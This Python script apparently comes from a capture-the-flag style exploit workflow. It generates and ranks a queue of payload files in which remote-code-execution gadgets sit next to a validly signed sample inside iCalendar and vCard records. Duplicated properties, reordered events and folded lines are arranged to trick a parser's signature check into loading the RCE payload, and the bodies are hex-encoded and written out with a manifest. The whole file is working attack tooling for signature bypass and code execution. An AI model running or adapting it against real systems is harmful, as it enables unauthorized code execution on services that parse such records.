#!/usr/bin/env python3
"""Build a compact queue for iCalendar/vCard folded-line parser differentials."""
from __future__ import annotations

import binascii
import hashlib
import importlib.util
import json
import re
import sys
import time
from pathlib import Path
from typing import Any

HERE = Path(__file__).resolve().parent
ORACLE = HERE / "live_logic_bypass_oracle.py"
OUT_ROOT = HERE / "inner-ical-vcard-payloads"


def load_oracle():
    spec = importlib.util.spec_from_file_location("live_logic_bypass_oracle", ORACLE)
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    assert spec.loader is not None
    spec.loader.exec_module(mod)
    return mod


def safe(text: str) -> str:
    return re.sub(r"[^A-Za-z0-9_.-]+", "_", text)[:180]


def latest_b64_files() -> list[Path]:
    files: list[Path] = []
    for root_name in ("rce-gadget-output", "manual-minimal-gadget-output"):
        dirs = sorted((HERE / root_name).glob("*/remote_flag"))
        if dirs:
            files.extend(sorted(dirs[-1].glob("*.b64.txt")))
    if not files:
        raise SystemExit("no remote_flag b64 files found; run RCE gadget builders first")
    return files


def outer_hex(inner: bytes) -> bytes:
    return binascii.hexlify(inner)


def fold_line(line: bytes, mode: str) -> bytes:
    if mode == "plain" or len(line) <= 72:
        return line
    prefix = b" " if mode == "fold_space" else b"\t"
    chunks = [line[:72]]
    rest = line[72:]
    while rest:
        chunks.append(prefix + rest[:71])
        rest = rest[71:]
    return b"\r\n".join(chunks)


def prop(name: bytes, value: bytes, mode: str) -> bytes:
    return fold_line(name + b":" + value, mode)


def block(lines: list[bytes]) -> bytes:
    return b"\r\n".join(lines) + b"\r\n"


def vcalendar(parts: list[bytes], mode: str) -> bytes:
    return block([b"BEGIN:VCALENDAR", b"VERSION:2.0", prop(b"PRODID", b"-//cucumber-farm//codex04//EN", mode), *parts, b"END:VCALENDAR"])


def vevent(uid: bytes, props: list[bytes], mode: str) -> list[bytes]:
    return [b"BEGIN:VEVENT", prop(b"UID", uid, mode), *props, b"END:VEVENT"]


def vcard(fn: bytes, props: list[bytes], mode: str) -> bytes:
    return block([b"BEGIN:VCARD", b"VERSION:4.0", prop(b"FN", fn, mode), *props, b"END:VCARD"])


def score(rec: dict[str, Any]) -> int:
    variant = str(rec.get("rce_variant", ""))
    pattern = str(rec.get("pattern", ""))
    fold_mode = str(rec.get("fold_mode", ""))
    component = str(rec.get("component", ""))
    value = 0
    if "subprocess_getoutput" in variant:
        value += 180
    if "flagonly" in variant:
        value += 120
    if "noeval" in variant:
        value += 90
    if "manual_noeval" in variant:
        value += 90
    if variant.startswith("p0_"):
        value += 70
    if "_state" in variant:
        value += 35
    if "valid_then_rce" in pattern or "active_next" in pattern or "index_one" in pattern:
        value += 70
    if "rce_then_valid" in pattern or "active_current" in pattern or "index_zero" in pattern:
        value += 35
    if "full_inner" in pattern or "duplicate" in pattern:
        value += 25
    if fold_mode != "plain":
        value += 15
    if component == "vcalendar":
        value += 10
    value -= int(rec.get("body_len", 0)) // 700
    return value


def feature_keys(rec: dict[str, Any]) -> list[str]:
    variant = str(rec.get("rce_variant", ""))
    return [
        f"pattern:{rec.get('pattern')}",
        f"fieldset:{rec.get('fieldset')}",
        f"fold_mode:{rec.get('fold_mode')}",
        f"component:{rec.get('component')}",
        "style:subprocess_getoutput" if "subprocess_getoutput" in variant else "",
        "style:manual" if "manual_noeval" in variant else "",
        "style:p0" if variant.startswith("p0_") else "",
        "style:state" if "_state" in variant else "",
        "style:flagonly" if "flagonly" in variant else "",
    ]


def make_records(valid_b64: bytes, valid_digest: bytes, rce_b64: bytes) -> list[tuple[str, str, str, str, bytes]]:
    fieldsets = [
        ("save_digest", b"X-SAVE", b"X-DIGEST"),
        ("payload_sig", b"X-PAYLOAD", b"X-SIG"),
        ("data_hash", b"X-DATA", b"X-HASH"),
    ]
    fold_modes = ["plain", "fold_space", "fold_tab"]
    rows: list[tuple[str, str, str, str, bytes]] = []
    valid_inner = valid_b64 + valid_digest
    rce_inner = rce_b64 + valid_digest

    for fieldset, payload_key, digest_key in fieldsets:
        for mode in fold_modes:
            valid_props = [prop(payload_key, valid_b64, mode), prop(digest_key, valid_digest, mode)]
            rce_props = [prop(payload_key, rce_b64, mode), prop(digest_key, valid_digest, mode)]
            rows.extend(
                [
                    (
                        "ical_duplicate_props_valid_then_rce",
                        fieldset,
                        mode,
                        "vcalendar",
                        vcalendar([*vevent(b"save", [*valid_props, *rce_props, prop(b"X-ACTIVE", b"next", mode)], mode)], mode),
                    ),
                    (
                        "ical_duplicate_props_rce_then_valid",
                        fieldset,
                        mode,
                        "vcalendar",
                        vcalendar([*vevent(b"save", [*rce_props, *valid_props, prop(b"X-ACTIVE", b"current", mode)], mode)], mode),
                    ),
                    (
                        "ical_events_valid_then_rce",
                        fieldset,
                        mode,
                        "vcalendar",
                        vcalendar([*vevent(b"current", valid_props, mode), *vevent(b"next", rce_props, mode), prop(b"X-ACTIVE", b"next", mode)], mode),
                    ),
                    (
                        "ical_events_rce_then_valid",
                        fieldset,
                        mode,
                        "vcalendar",
                        vcalendar([*vevent(b"next", rce_props, mode), *vevent(b"current", valid_props, mode), prop(b"X-ACTIVE", b"current", mode)], mode),
                    ),
                    (
                        "vcard_duplicate_props_valid_then_rce",
                        fieldset,
                        mode,
                        "vcard",
                        vcard(b"save", [*valid_props, *rce_props, prop(b"X-ACTIVE", b"next", mode)], mode),
                    ),
                    (
                        "vcard_duplicate_props_rce_then_valid",
                        fieldset,
                        mode,
                        "vcard",
                        vcard(b"save", [*rce_props, *valid_props, prop(b"X-ACTIVE", b"current", mode)], mode),
                    ),
                    (
                        "vcard_cards_valid_then_rce",
                        fieldset,
                        mode,
                        "vcard_list",
                        vcard(b"current", valid_props, mode) + vcard(b"next", [*rce_props, prop(b"X-ACTIVE", b"next", mode)], mode),
                    ),
                    (
                        "vcard_cards_rce_then_valid",
                        fieldset,
                        mode,
                        "vcard_list",
                        vcard(b"next", rce_props, mode) + vcard(b"current", [*valid_props, prop(b"X-ACTIVE", b"current", mode)], mode),
                    ),
                ]
            )

    for mode in fold_modes:
        valid_prop = prop(b"X-INNER", valid_inner, mode)
        rce_prop = prop(b"X-INNER", rce_inner, mode)
        rows.extend(
            [
                (
                    "ical_full_inner_duplicate_valid_then_rce",
                    "inner",
                    mode,
                    "vcalendar",
                    vcalendar([*vevent(b"inner", [valid_prop, rce_prop, prop(b"X-ACTIVE", b"next", mode)], mode)], mode),
                ),
                (
                    "ical_full_inner_active_next",
                    "inner",
                    mode,
                    "vcalendar",
                    vcalendar(
                        [
                            *vevent(b"current", [valid_prop], mode),
                            *vevent(b"next", [rce_prop], mode),
                            prop(b"X-ACTIVE", b"next", mode),
                        ],
                        mode,
                    ),
                ),
                (
                    "ical_full_inner_index_one",
                    "inner",
                    mode,
                    "vcalendar",
                    vcalendar(
                        [
                            *vevent(b"0", [valid_prop], mode),
                            *vevent(b"1", [rce_prop], mode),
                            prop(b"X-ACTIVE-INDEX", b"1", mode),
                        ],
                        mode,
                    ),
                ),
                (
                    "ical_full_inner_duplicate_rce_then_valid",
                    "inner",
                    mode,
                    "vcalendar",
                    vcalendar([*vevent(b"inner", [rce_prop, valid_prop, prop(b"X-ACTIVE", b"current", mode)], mode)], mode),
                ),
                (
                    "vcard_full_inner_duplicate_valid_then_rce",
                    "inner",
                    mode,
                    "vcard",
                    vcard(b"inner", [valid_prop, rce_prop, prop(b"X-ACTIVE", b"next", mode)], mode),
                ),
                (
                    "vcard_full_inner_active_next",
                    "inner",
                    mode,
                    "vcard_list",
                    vcard(b"current", [valid_prop], mode) + vcard(b"next", [rce_prop, prop(b"X-ACTIVE", b"next", mode)], mode),
                ),
            ]
        )
    return rows


def main() -> int:
    oracle = load_oracle()
    sample = oracle.SAMPLES[5]
    valid_b64 = sample["b64"].encode("ascii")
    valid_digest = sample["digest"].encode("ascii")

    candidates: list[dict[str, Any]] = []
    for variant_path in latest_b64_files():
        variant_name = variant_path.stem.replace(".b64", "")
        rce_b64 = variant_path.read_bytes().strip()
        for pattern_name, fieldset, fold_mode, component, inner in make_records(valid_b64, valid_digest, rce_b64):
            body = outer_hex(inner)
            candidates.append(
                {
                    "label": safe(f"{len(candidates):05d}_ical_vcard_{pattern_name}_{fieldset}_{fold_mode}_{component}_{variant_name}.bak"),
                    "body": body,
                    "loader_target": "rce_inner_ical_vcard",
                    "rce_variant": variant_name,
                    "pattern": pattern_name,
                    "fieldset": fieldset,
                    "fold_mode": fold_mode,
                    "component": component,
                    "inner_len": len(inner),
                    "body_len": len(body),
                    "body_sha256": hashlib.sha256(body).hexdigest(),
                    "note": "valid signed sample and RCE material are embedded in iCalendar/vCard records to target folded-line parser selection bugs",
                }
            )

    candidates.sort(key=lambda rec: (-score(rec), rec["body_len"], rec["label"]))
    selected: list[dict[str, Any]] = []
    covered = set()
    selected_hashes = set()
    required = {key for rec in candidates for key in feature_keys(rec) if key}
    for rec in candidates:
        rec_hash = rec["body_sha256"]
        if rec_hash in selected_hashes:
            continue
        gain = len({key for key in feature_keys(rec) if key and key not in covered})
        if gain or len(selected) < 64:
            selected.append(rec)
            selected_hashes.add(rec_hash)
            covered.update(key for key in feature_keys(rec) if key)
        if len(selected) >= 96 and covered >= required:
            break
    for rec in candidates:
        if len(selected) >= 96:
            break
        if rec["body_sha256"] in selected_hashes:
            continue
        selected.append(rec)
        selected_hashes.add(rec["body_sha256"])

    out_dir = OUT_ROOT / time.strftime("%Y%m%d-%H%M%S")
    payload_dir = out_dir / "payloads"
    payload_dir.mkdir(parents=True, exist_ok=True)
    manifest_rows = []
    for idx, rec in enumerate(selected, 1):
        dst = payload_dir / rec["label"]
        dst.write_bytes(rec.pop("body"))
        rec["selected_file"] = str(dst.relative_to(HERE))
        rec["inner_ical_vcard_rank"] = idx
        rec["inner_ical_vcard_score"] = score(rec)
        manifest_rows.append(rec)

    counts: dict[str, dict[str, int]] = {"patterns": {}, "fieldsets": {}, "fold_modes": {}, "components": {}, "variants": {}}
    for rec in manifest_rows:
        for bucket, key_name in (
            ("patterns", str(rec.get("pattern"))),
            ("fieldsets", str(rec.get("fieldset"))),
            ("fold_modes", str(rec.get("fold_mode"))),
            ("components", str(rec.get("component"))),
            ("variants", str(rec.get("rce_variant"))),
        ):
            counts[bucket][key_name] = counts[bucket].get(key_name, 0) + 1

    manifest = {
        "sample_id": sample["id"],
        "sample_digest": sample["digest"],
        "candidate_count": len(candidates),
        "selected_count": len(manifest_rows),
        "coverage_feature_count": len(covered),
        "required_feature_count": len(required),
        "counts": counts,
        "selected": manifest_rows,
    }
    (out_dir / "manifest.json").write_text(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True), encoding="utf-8")
    print(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True))
    return 0 if manifest_rows else 1


if __name__ == "__main__":
    raise SystemExit(main())
